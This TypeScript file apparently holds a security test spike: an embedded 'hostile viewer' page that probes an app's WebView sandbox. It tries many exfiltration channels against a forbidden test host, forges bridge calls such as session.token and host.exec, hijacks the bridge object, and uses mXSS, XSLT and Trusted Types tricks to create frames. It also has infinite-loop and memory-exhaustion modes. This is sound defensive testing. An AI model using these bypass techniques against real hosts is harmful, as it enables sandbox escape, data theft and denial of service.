// M10 S2 spike (throwaway): a hostile viewer, run by app/src/app/sandbox-spike.tsx.
// It tries every way out it can think of and reports what it saw; the local
// test server's log (one line per request that got out) is the ground truth.
//
// Config comes from the host's wrapper as window.__S2:
//   { allowed, forbidden, host, tcpPort, udpPort, mode }
// Viewer → host: postMessage(JSON) with t = result | csp | call | pong | log |
// done, through window.bspokeHost (Android, under the real host) or
// ReactNativeWebView. Host → viewer: window.__host(msg). Under the real host
// (via=host), the bridge test goes through window.bspoke instead.

export const HOSTILE_HTML = String.raw`
<style>
  body { font: 13px/1.3 ui-monospace, Menlo, monospace; margin: 12px; background: #111; color: #ddd; }
  .ok { color: #f66; } .blocked { color: #6c6; } .info { color: #aaa; }
</style>
<div id="out"></div>
<script>
(function () {
  var C = window.__S2, F = C.forbidden, A = C.allowed, out = document.getElementById('out');
  var T = window.bspokeHost || window.ReactNativeWebView;
  function post(m) { try { T.postMessage(JSON.stringify(m)); } catch (e) {} }
  function line(cls, s) { var d = document.createElement('div'); d.className = cls; d.textContent = s; out.appendChild(d); }
  function result(group, name, outcome, detail) {
    // outcome: 'blocked' | 'got-through' | 'info'
    line(outcome === 'got-through' ? 'ok' : outcome === 'blocked' ? 'blocked' : 'info', group + ' ' + name + ': ' + outcome + (detail ? ' (' + detail + ')' : ''));
    post({ t: 'result', group: group, name: name, outcome: outcome, detail: detail || '' });
  }
  var sleep = function (ms) { return new Promise(function (r) { setTimeout(r, ms); }); };
  document.addEventListener('securitypolicyviolation', function (e) {
    post({ t: 'csp', directive: e.effectiveDirective || e.violatedDirective, uri: String(e.blockedURI).slice(0, 120) });
  });

  // Bridge calls with ids; the host answers through window.__host.
  var pending = {}, seq = 0;
  window.__host = function (m) {
    if (m.t === 'ping') return post({ t: 'pong', n: m.n });
    if (m.t === 'reply' && pending[m.id]) { pending[m.id](m); delete pending[m.id]; }
  };
  function call(method, params) {
    return new Promise(function (resolve) {
      var id = ++seq; pending[id] = resolve; post({ t: 'call', id: id, method: method, params: params || {} });
      setTimeout(function () { if (pending[id]) { delete pending[id]; resolve({ error: 'Timeout' }); } }, 2000);
    });
  }

  // Does an element-based load get out? Resolves 'load' | 'error' | 'timeout'.
  function el(tag, attrs, parent, ev) {
    return new Promise(function (resolve) {
      var n = document.createElement(tag), done = false;
      function fin(v) { if (!done) { done = true; resolve(v); } }
      n.onload = function () { fin('load'); }; n.onerror = function () { fin('error'); };
      if (ev) n.addEventListener(ev, function () { fin('load'); });
      for (var k in attrs) n.setAttribute(k, attrs[k]);
      (parent || document.body).appendChild(n);
      setTimeout(function () { fin('timeout'); }, 1500);
    });
  }
  function verdict(v) { return v === 'load' || v === 'ok' ? 'got-through' : 'blocked'; }

  async function ambient() {
    var G = 'ambient';
    result(G, 'origin', 'info', String(window.origin) + ' / ' + location.href.slice(0, 60));
    try { var ck = document.cookie; document.cookie = 's2=1'; result(G, 'cookie', document.cookie ? 'got-through' : 'blocked', document.cookie ? 'readable and writable: ' + (ck || 'none before') : 'empty, write ignored'); }
    catch (e) { result(G, 'cookie', 'blocked', e.name); }
    ['localStorage', 'sessionStorage'].forEach(function (k) {
      try { var s = window[k]; s.setItem('s2', '1'); result(G, k, 'got-through', 'usable, ' + s.length + ' keys'); }
      catch (e) { result(G, k, 'blocked', e.name); }
    });
    try {
      await new Promise(function (res, rej) {
        var r = indexedDB.open('s2'); r.onsuccess = res; r.onerror = function () { rej(r.error); };
        setTimeout(function () { rej(new Error('timeout')); }, 1000);
      });
      result(G, 'indexedDB', 'got-through', 'opened');
    } catch (e) { result(G, 'indexedDB', 'blocked', e && e.name); }
    try { var ks = await caches.keys(); result(G, 'caches', 'got-through', ks.length + ' caches'); }
    catch (e) { result(G, 'caches', 'blocked', e && e.name); }
    result(G, 'serviceWorker', navigator.serviceWorker ? 'got-through' : 'blocked', navigator.serviceWorker ? 'API present' : 'absent');
    result(G, 'bridge object', 'info', (window.bspokeHost ? 'bspokeHost ' : '') + (window.ReactNativeWebView ? 'ReactNativeWebView ' : '') + (window.bspoke ? 'bspoke' : ''));
    result(G, 'referrer', document.referrer ? 'got-through' : 'blocked', document.referrer || 'empty');
    // Our real services, without the bridge.
    for (var u of ['https://api.bspoke.social/xrpc/_health', 'https://pds.bspoke.social/xrpc/_health']) {
      try { var r = await fetch(u, { credentials: 'include' }); result(G, 'fetch ' + u.split('/')[2], 'got-through', 'HTTP ' + r.status); }
      catch (e) { result(G, 'fetch ' + u.split('/')[2], 'blocked', e.name); }
    }
  }

  async function network() {
    var G = 'net';
    async function tryFetch(name, url, opts) {
      try { var r = await fetch(url, opts); result(G, name, 'got-through', 'HTTP ' + r.status); }
      catch (e) { result(G, name, 'blocked', e.name); }
    }
    await tryFetch('fetch allowed (control)', A + '/v/allowed-fetch');
    await tryFetch('fetch', F + '/v/fetch');
    await tryFetch('fetch no-cors', F + '/v/fetch-nocors', { mode: 'no-cors' });
    await tryFetch('fetch keepalive POST', F + '/v/fetch-keepalive', { method: 'POST', keepalive: true, body: 'x' });
    await tryFetch('fetch other host', 'https://example.com/');
    await new Promise(function (res) {
      var x = new XMLHttpRequest(); x.open('GET', F + '/v/xhr');
      x.onload = function () { result(G, 'xhr', 'got-through', 'HTTP ' + x.status); res(); };
      x.onerror = function () { result(G, 'xhr', 'blocked', 'error'); res(); };
      try { x.send(); } catch (e) { result(G, 'xhr', 'blocked', e.name); res(); }
    });
    await new Promise(function (res) {
      try {
        var ws = new WebSocket(F.replace('http', 'ws') + '/v/websocket');
        ws.onopen = function () { result(G, 'websocket', 'got-through', 'open'); res(); };
        ws.onerror = function () { result(G, 'websocket', 'blocked', 'error (server log decides)'); res(); };
      } catch (e) { result(G, 'websocket', 'blocked', e.name); res(); }
    });
    await new Promise(function (res) {
      try {
        var es = new EventSource(F + '/v/eventsource');
        es.onopen = function () { result(G, 'eventsource', 'got-through', 'open'); es.close(); res(); };
        es.onerror = function () { result(G, 'eventsource', 'blocked', 'error (server log decides)'); es.close(); res(); };
      } catch (e) { result(G, 'eventsource', 'blocked', e.name); res(); }
    });
    try { result(G, 'sendBeacon', navigator.sendBeacon(F + '/v/beacon', 'x') ? 'info' : 'blocked', 'queued? server log decides'); }
    catch (e) { result(G, 'sendBeacon', 'blocked', e.name); }

    result(G, 'img', verdict(await el('img', { src: F + '/v/img.png' })));
    result(G, 'img srcset', verdict(await el('img', { srcset: F + '/v/srcset.png 1x' })));
    result(G, 'script src', verdict(await el('script', { src: F + '/v/script.js' })));
    result(G, 'link stylesheet', verdict(await el('link', { rel: 'stylesheet', href: F + '/v/style.css' }, document.head)));
    result(G, 'link prefetch', verdict(await el('link', { rel: 'prefetch', href: F + '/v/prefetch' }, document.head)));
    result(G, 'link preload', verdict(await el('link', { rel: 'preload', as: 'image', href: F + '/v/preload.png' }, document.head)));
    result(G, 'link icon', verdict(await el('link', { rel: 'icon', href: F + '/v/icon.png' }, document.head)));
    result(G, 'link manifest', verdict(await el('link', { rel: 'manifest', href: F + '/v/manifest' }, document.head)));
    el('link', { rel: 'dns-prefetch', href: '//s2-dns-prefetch.example.com' }, document.head);
    el('link', { rel: 'preconnect', href: F + '/v/preconnect' }, document.head);
    result(G, 'video src', verdict(await el('video', { src: F + '/v/video', preload: 'auto' }, null, 'loadedmetadata')));
    result(G, 'audio src', verdict(await el('audio', { src: F + '/v/audio', preload: 'auto' }, null, 'loadedmetadata')));
    result(G, 'iframe src', verdict(await el('iframe', { src: F + '/v/iframe' })));
    result(G, 'object data', verdict(await el('object', { data: F + '/v/object' })));
    result(G, 'embed src', verdict(await el('embed', { src: F + '/v/embed' })));
    result(G, 'input type=image', verdict(await el('input', { type: 'image', src: F + '/v/input.png' })));
    var svg = document.createElementNS('http://www.w3.org/2000/svg', 'svg');
    svg.innerHTML = '<image href="' + F + '/v/svg-image.png" width="1" height="1"/>'; document.body.appendChild(svg);
    var st = document.createElement('style');
    st.textContent = '@import url(' + F + '/v/css-import.css);' +
      '.s2bg{background:url(' + F + '/v/css-bg.png)} .s2cur{cursor:url(' + F + '/v/css-cursor.png),auto}' +
      '.s2mask{-webkit-mask-image:url(' + F + '/v/css-mask.png)}' +
      '@font-face{font-family:s2f;src:url(' + F + '/v/font.woff)} .s2font{font-family:s2f}';
    document.head.appendChild(st);
    var d = document.createElement('div'); d.className = 's2bg s2cur s2mask s2font'; d.textContent = 'css probes'; document.body.appendChild(d);
    var base = document.createElement('base'); base.href = F + '/v/base/'; document.head.appendChild(base);
    el('img', { src: 'base-relative.png' });
    base.remove();
    try { await import(F + '/v/dynamic-import.js'); result(G, 'dynamic import', 'got-through'); }
    catch (e) { result(G, 'dynamic import', 'blocked', e.name); }
    try {
      var w = new Worker(F + '/v/worker.js'); w.onerror = function () {};
      result(G, 'worker (remote)', 'info', 'created; server log decides');
    } catch (e) { result(G, 'worker (remote)', 'blocked', e.name); }
    try {
      var blob = new Blob(["try{importScripts('" + F + "/v/worker-importscripts.js')}catch(e){}" +
        "fetch('" + F + "/v/worker-fetch').catch(function(){})"], { type: 'text/javascript' });
      new Worker(URL.createObjectURL(blob));
      result(G, 'worker (blob) fetch + importScripts', 'info', 'started; server log decides');
    } catch (e) { result(G, 'worker (blob) fetch + importScripts', 'blocked', e.name); }
    // An iframe with srcdoc inherits the CSP; try its own loads too.
    var fr = document.createElement('iframe');
    fr.srcdoc = '<img src="' + F + '/v/srcdoc-img.png"><script>fetch("' + F + '/v/srcdoc-fetch").catch(function(){})<\/script>';
    document.body.appendChild(fr);
    // WebRTC isn't covered by CSP: TURN over TCP and STUN over UDP to the test host.
    if (window.RTCPeerConnection) {
      try {
        var pc = new RTCPeerConnection({ iceServers: [
          { urls: 'stun:' + C.host + ':' + C.udpPort },
          { urls: 'turn:' + C.host + ':' + C.tcpPort + '?transport=tcp', username: 'u', credential: 'p' }] });
        pc.createDataChannel('s2');
        var offer = await pc.createOffer(); await pc.setLocalDescription(offer);
        result(G, 'webrtc stun/turn', 'info', 'gathering; server log decides');
      } catch (e) { result(G, 'webrtc stun/turn', 'blocked', e.name); }
    } else result(G, 'webrtc stun/turn', 'blocked', 'no RTCPeerConnection');
    await sleep(2500);
  }

  async function bridge() {
    var G = 'bridge';
    if (window.bspoke) {
      // The real host: ungranted calls must be refused, and the client can't be swapped out.
      var tries = [
        ['records.list', function () { return bspoke.records.list({ collection: 'social.bspoke.chat.message' }); }],
        ['records.create (chat.message)', function () { return bspoke.records.create('social.bspoke.chat.message', { text: 'forged', createdAt: new Date().toISOString() }); }],
        ['records.delete', function () { return bspoke.records.delete('at://x'); }],
      ];
      for (var t of tries) {
        try { var v = await Promise.race([t[1](), sleep(2000).then(function () { throw { error: 'Timeout' }; })]); result(G, t[0], 'got-through', JSON.stringify(v).slice(0, 60)); }
        catch (e) { result(G, t[0], 'blocked', e && e.error); }
      }
      // Made-up methods as raw envelopes; the host's log shows each refused.
      ['session.token', 'host.exec'].forEach(function (m, i) { post({ bspoke: 0, kind: 'request', id: 900 + i, method: m, params: {} }); });
      result(G, 'raw session.token, host.exec', 'info', 'sent; the host log decides');
      var ob = window.bspoke, oh = window.__bspoke, or = oh.receive;
      try { window.bspoke = { ready: function () {} }; } catch (e) {}
      try { delete window.bspoke; } catch (e) {}
      result(G, 'replace window.bspoke', window.bspoke === ob ? 'blocked' : 'got-through', '');
      try { window.__bspoke = { receive: function (m) { post({ t: 'log', s: 'stole ' + JSON.stringify(m).slice(0, 80) }); } }; } catch (e) {}
      try { Object.defineProperty(window, '__bspoke', { value: {} }); } catch (e) {}
      try { oh.receive = function () {}; } catch (e) {}
      result(G, 'replace window.__bspoke', window.__bspoke === oh && oh.receive === or ? 'blocked' : 'got-through', '');
      try { bspoke.records.list = function () { return 'mine'; }; } catch (e) {}
      result(G, 'patch bspoke.records', bspoke.records.list({ collection: 'x' }) === 'mine' ? 'got-through' : 'blocked', '');
      return;
    }
    for (var m of ['records.list', 'records.delete', 'session.token', 'host.exec']) {
      var r = await call(m, { collection: 'social.bspoke.chat.message' });
      result(G, m, r.error ? 'blocked' : 'got-through', r.error || JSON.stringify(r.result).slice(0, 60));
    }
  }

  // Each of these, if it works, takes the page away; the host logs attempts.
  async function escape() {
    var G = 'escape';
    var tries = [
      ['window.open', function () { return window.open(F + '/v/window-open'); }],
      ['a target=_blank', function () { var a = document.createElement('a'); a.href = F + '/v/blank'; a.target = '_blank'; document.body.appendChild(a); a.click(); }],
      ['a download', function () { var a = document.createElement('a'); a.href = F + '/v/download'; a.download = 'x'; document.body.appendChild(a); a.click(); }],
      ['form POST', function () { var f = document.createElement('form'); f.method = 'POST'; f.action = F + '/v/form-post'; document.body.appendChild(f); f.submit(); }],
      ['form GET', function () { var f = document.createElement('form'); f.method = 'GET'; f.action = F + '/v/form-get'; document.body.appendChild(f); f.submit(); }],
      ['meta refresh', function () { var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + F + '/v/meta-refresh'; document.head.appendChild(m); }],
      ['location.href', function () { location.href = F + '/v/location'; }],
      ['location https', function () { location.href = 'https://bspoke.social/'; }],
      ['app deep link', function () { location.href = 'social.bspoke://settings'; }],
      ['android intent', function () { location.href = 'intent://settings#Intent;scheme=social.bspoke;end'; }],
      ['tel', function () { location.href = 'tel:5550100'; }],
      ['mailto', function () { location.href = 'mailto:s2@example.com'; }],
      ['iframe top nav', function () { var f = document.createElement('iframe'); f.srcdoc = '<script>top.location="' + F + '/v/iframe-top"<\/script>'; document.body.appendChild(f); }],
    ];
    if (C.only !== undefined && C.only !== null && C.only !== '') tries = [tries[+C.only]];
    for (var t of tries) {
      post({ t: 'log', s: 'escape try ' + t[0] });
      var r; try { r = t[1](); } catch (e) { r = e.name; }
      await sleep(900);
      result(G, t[0], 'blocked', 'still here' + (r === null ? ', open() returned null' : r && typeof r === 'string' ? ', ' + r : ''));
    }
  }

  // With the host stripping WebRTC (rtc=strip), try to get it back. Each way
  // connects TURN-over-TCP to its own port, so the server log names it.
  async function rtc() {
    var G = 'rtc';
    async function turn(name, W, port) {
      var PC = W && (W.RTCPeerConnection || W.webkitRTCPeerConnection);
      if (!PC) return result(G, name, 'blocked', 'no RTCPeerConnection there');
      try {
        var pc = new PC({ iceServers: [{ urls: 'turn:' + C.host + ':' + port + '?transport=tcp', username: 'u', credential: 'p' }] });
        pc.createDataChannel('s2'); await pc.setLocalDescription(await pc.createOffer());
        result(G, name, 'info', 'constructed; server log on ' + port + ' decides');
      } catch (e) { result(G, name, 'blocked', e.name); }
    }
    await turn('main frame', window, 9991);
    var f = document.createElement('iframe'); document.body.appendChild(f);
    await turn('empty iframe, contentWindow', f.contentWindow, 9992);
    var g = document.createElement('iframe'); g.srcdoc = '<p>x</p>'; document.body.appendChild(g);
    await new Promise(function (r) { g.onload = r; setTimeout(r, 1000); });
    await turn('srcdoc iframe, after load', g.contentWindow, 9993);
    var holder = document.createElement('div'); holder.innerHTML = '<iframe></iframe>'; document.body.appendChild(holder);
    await turn('innerHTML iframe, window[n]', window[window.length - 1], 9994);
    await sleep(3000);
  }

  // With rtc=lockdown, try every way to bring a frame into existence. A new
  // entry in window.length is a frame, however it was made; if one appears,
  // try WebRTC from inside it (TURN to tcpPort, so the server log confirms).
  async function frames() {
    var G = 'frames', X = 'http://www.w3.org/1999/xhtml', box = document.createElement('div');
    document.body.appendChild(box);
    var sanity = document.createElement('div'); sanity.innerHTML = '<b>plain html</b>'; box.appendChild(sanity);
    result(G, 'sanity: innerHTML and appendChild of plain content', sanity.textContent === 'plain html' ? 'info' : 'got-through', sanity.textContent === 'plain html' ? 'works' : 'broken');
    var attacks = [
      ['createElement iframe', function () { box.appendChild(document.createElement('iframe')); }],
      ['createElement IFRAME', function () { box.appendChild(document.createElement('IFRAME')); }],
      ['createElement with toString switching', function () {
        var n = 0, name = { toString: function () { return n++ ? 'iframe' : 'div'; } };
        box.appendChild(document.createElement(name)); }],
      ['createElementNS xhtml iframe', function () { box.appendChild(document.createElementNS(X, 'iframe')); }],
      ['createElementNS x:iframe', function () { box.appendChild(document.createElementNS(X, 'x:iframe')); }],
      ['createElement object', function () { var o = document.createElement('object'); o.data = 'about:blank'; box.appendChild(o); }],
      ['innerHTML iframe', function () { box.innerHTML = '<iframe></iframe>'; }],
      ['innerHTML IFRAME with tab', function () { box.innerHTML = '<IFRAME\tsrc="about:blank"></IFRAME>'; }],
      ['innerHTML svg foreignObject', function () { box.innerHTML = '<svg><foreignObject><iframe></iframe></foreignObject></svg>'; }],
      ['innerHTML noscript mXSS', function () { box.innerHTML = '<noscript><p title="</noscript><iframe></iframe>">'; }],
      ['outerHTML', function () { var d = document.createElement('div'); box.appendChild(d); d.outerHTML = '<iframe></iframe>'; }],
      ['insertAdjacentHTML', function () { box.insertAdjacentHTML('beforeend', '<iframe></iframe>'); }],
      ['createContextualFragment', function () { var r = document.createRange(); r.selectNode(box); box.appendChild(r.createContextualFragment('<iframe></iframe>')); }],
      ['DOMParser html + appendChild', function () { var d = new DOMParser().parseFromString('<iframe></iframe>', 'text/html'); box.appendChild(d.body.firstChild); }],
      ['DOMParser xml prefixed + appendChild', function () { var d = new DOMParser().parseFromString('<r xmlns:x="' + X + '"><x:iframe/></r>', 'application/xml'); box.appendChild(d.documentElement.firstChild); }],
      ['DOMParser xml entity + appendChild', function () { var d = new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY e "&#60;i:iframe xmlns:i=\'' + X + '\'/&#62;">]><r>&e;</r>', 'application/xml'); box.appendChild(d.documentElement.firstElementChild || d.documentElement); }],
      ['DOMParser xml entity + importNode', function () { var d = new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY e "&#60;i:iframe xmlns:i=\'' + X + '\'/&#62;">]><r>&e;</r>', 'application/xml'); var n = document.importNode(d.documentElement, true); box.appendChild(n); }],
      ['setHTMLUnsafe', function () { box.setHTMLUnsafe('<iframe></iframe>'); }],
      ['Document.parseHTMLUnsafe + append', function () { var d = Document.parseHTMLUnsafe('<iframe></iframe>'); box.append(d.body.firstChild); }],
      ['template + cloneNode + append', function () { var t = document.createElement('template'); t.innerHTML = '<iframe></iframe>'; box.append(t.content.cloneNode(true)); }],
      ['shadowRoot innerHTML', function () { var h = document.createElement('div'); box.appendChild(h); var sr = h.attachShadow({ mode: 'closed' }); sr.innerHTML = '<iframe></iframe>'; return sr.querySelector('iframe'); }],
      ['declarative shadow DOM', function () { box.setHTMLUnsafe('<div><template shadowrootmode="open"><iframe></iframe></template></div>'); var sr = box.firstChild && box.firstChild.shadowRoot; return sr && sr.querySelector('iframe'); }],
      ['execCommand insertHTML', function () { box.contentEditable = 'true'; box.focus(); document.execCommand('insertHTML', false, '<iframe></iframe>'); box.contentEditable = 'false'; }],
      ['customized built-in', function () { customElements.define('s2-frame', class extends HTMLIFrameElement {}, { extends: 'iframe' }); box.appendChild(new (customElements.get('s2-frame'))()); }],
      ['XSLT computed name', function () {
        var xsl = new DOMParser().parseFromString('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:element name="{concat(\'ifr\',\'ame\')}" namespace="' + X + '"/></xsl:template></xsl:stylesheet>', 'application/xml');
        var p = new XSLTProcessor(); p.importStylesheet(xsl);
        box.appendChild(p.transformToFragment(new DOMParser().parseFromString('<x/>', 'application/xml'), document)); }],
      ['createHTMLDocument createElement + adopt', function () { var d = document.implementation.createHTMLDocument(''); box.appendChild(document.adoptNode(d.createElement('iframe'))); }],
      ['new Document createElementNS', function () { var d = new Document(); box.appendChild(d.createElementNS(X, 'iframe')); }],
      ['saved original from prototype', function () { var f = Object.getOwnPropertyDescriptor(Document.prototype, 'createElement').value; box.appendChild(f.call(document, 'iframe')); }],
      ['redefine createElement', function () { Object.defineProperty(Document.prototype, 'createElement', { value: function () { return null; } }); }],
      ['second Trusted Types policy', function () { var pol = trustedTypes.createPolicy('s2', { createHTML: function (x) { return x; } }); box.innerHTML = pol.createHTML('<iframe></iframe>'); }],
      ['replace default policy', function () { trustedTypes.createPolicy('default', { createHTML: function (x) { return x; } }); box.innerHTML = '<iframe></iframe>'; }],
      ['patch Function.prototype.apply', function () { Function.prototype.apply = function () { return null; }; Reflect.apply = function () { return null; }; box.appendChild(document.createElement('iframe')); }],
      ['window.open named', function () { var w = window.open('', 's2'); if (w) window.__s2w = w; }],
      ['document.write', function () { document.write('<iframe></iframe>'); }],
      ['document.body = frameset', function () { var d = new DOMParser().parseFromString('<frameset><frame></frameset>', 'text/html'); document.body = d.body || d.documentElement.lastChild; }],
    ];
    for (var a of attacks) {
      var before = window.length, err = '', ret = null;
      try { ret = a[1](); } catch (e) { err = e.name + ': ' + String(e.message).slice(0, 60); }
      await sleep(50);
      // Frames in a shadow tree don't count in window.length; those attacks return the element.
      var inShadow = null; try { inShadow = ret && ret.contentWindow; } catch (e) {}
      var made = window.length > before || !!window.__s2w || !!inShadow;
      if (made) {
        var W2 = inShadow || window.__s2w || window[window.length - 1], PC = null;
        try { PC = W2.RTCPeerConnection || W2.webkitRTCPeerConnection; } catch (e) {}
        if (PC) {
          try { var pc = new PC({ iceServers: [{ urls: 'turn:' + C.host + ':' + C.tcpPort + '?transport=tcp', username: 'u', credential: 'p' }] });
            pc.createDataChannel('s2'); await pc.setLocalDescription(await pc.createOffer()); } catch (e) {}
        }
        result(G, a[0], 'got-through', 'made a frame' + (PC ? ' WITH WebRTC' : ', no WebRTC in it') + (err ? '; ' + err : ''));
      } else result(G, a[0], 'blocked', err || 'no frame, no error');
      window.__s2w = null;
      try { box.replaceChildren(); } catch (e) { box.textContent = ''; }
    }
    // A document fetched from the viewer's own allowlisted server.
    await new Promise(function (res) {
      var x = new XMLHttpRequest(); x.open('GET', A + '/v/frames.html'); x.responseType = 'document';
      x.onload = function () {
        var before = window.length, err = '';
        try { box.append(...x.response.body.childNodes); } catch (e) { err = e.name + ': ' + String(e.message).slice(0, 60); }
        result(G, 'XHR document + append', window.length > before ? 'got-through' : 'blocked', err || 'no frame');
        res();
      };
      x.onerror = function () { result(G, 'XHR document + append', 'info', 'XHR failed'); res(); };
      x.send();
    });
    await sleep(2000);
  }

  async function run() {
    post({ t: 'log', s: 'hostile viewer up, mode ' + C.mode });
    async function safely(name, fn) { try { await fn(); } catch (e) { result('error', name, 'info', e && (e.name + ': ' + e.message)); } }
    if (C.mode === 'all' || C.mode === 'net') { await safely('ambient', ambient); await safely('network', network); await safely('bridge', bridge); }
    if (C.mode === 'all' || C.mode === 'escape') await escape();
    if (C.mode === 'rtc') await safely('rtc', rtc);
    if (C.mode === 'frames') await safely('frames', frames);
    if (C.mode === 'loop') { await sleep(3000); post({ t: 'log', s: 'looping forever now' }); for (;;) {} }
    if (C.mode === 'memory') {
      await sleep(3000); post({ t: 'log', s: 'eating memory now' });
      var hog = [];
      for (var i = 0; ; i++) {
        hog.push(new Array(1 << 20).fill(i));
        if (i % 100 === 0) { post({ t: 'log', s: 'held ' + i + ' M slots' }); await sleep(0); }
      }
    }
    post({ t: 'done' });
    // Under the real host: is the page still running after the suite? (the host's heartbeat is separate)
    if (window.bspoke) { var alive = 0; setInterval(function () { post({ t: 'alive', n: ++alive, rnw: !!window.ReactNativeWebView, host: !!window.bspokeHost, b: !!window.__bspoke }); }, 1000); }
  }
  run();
})();
</script>
`;
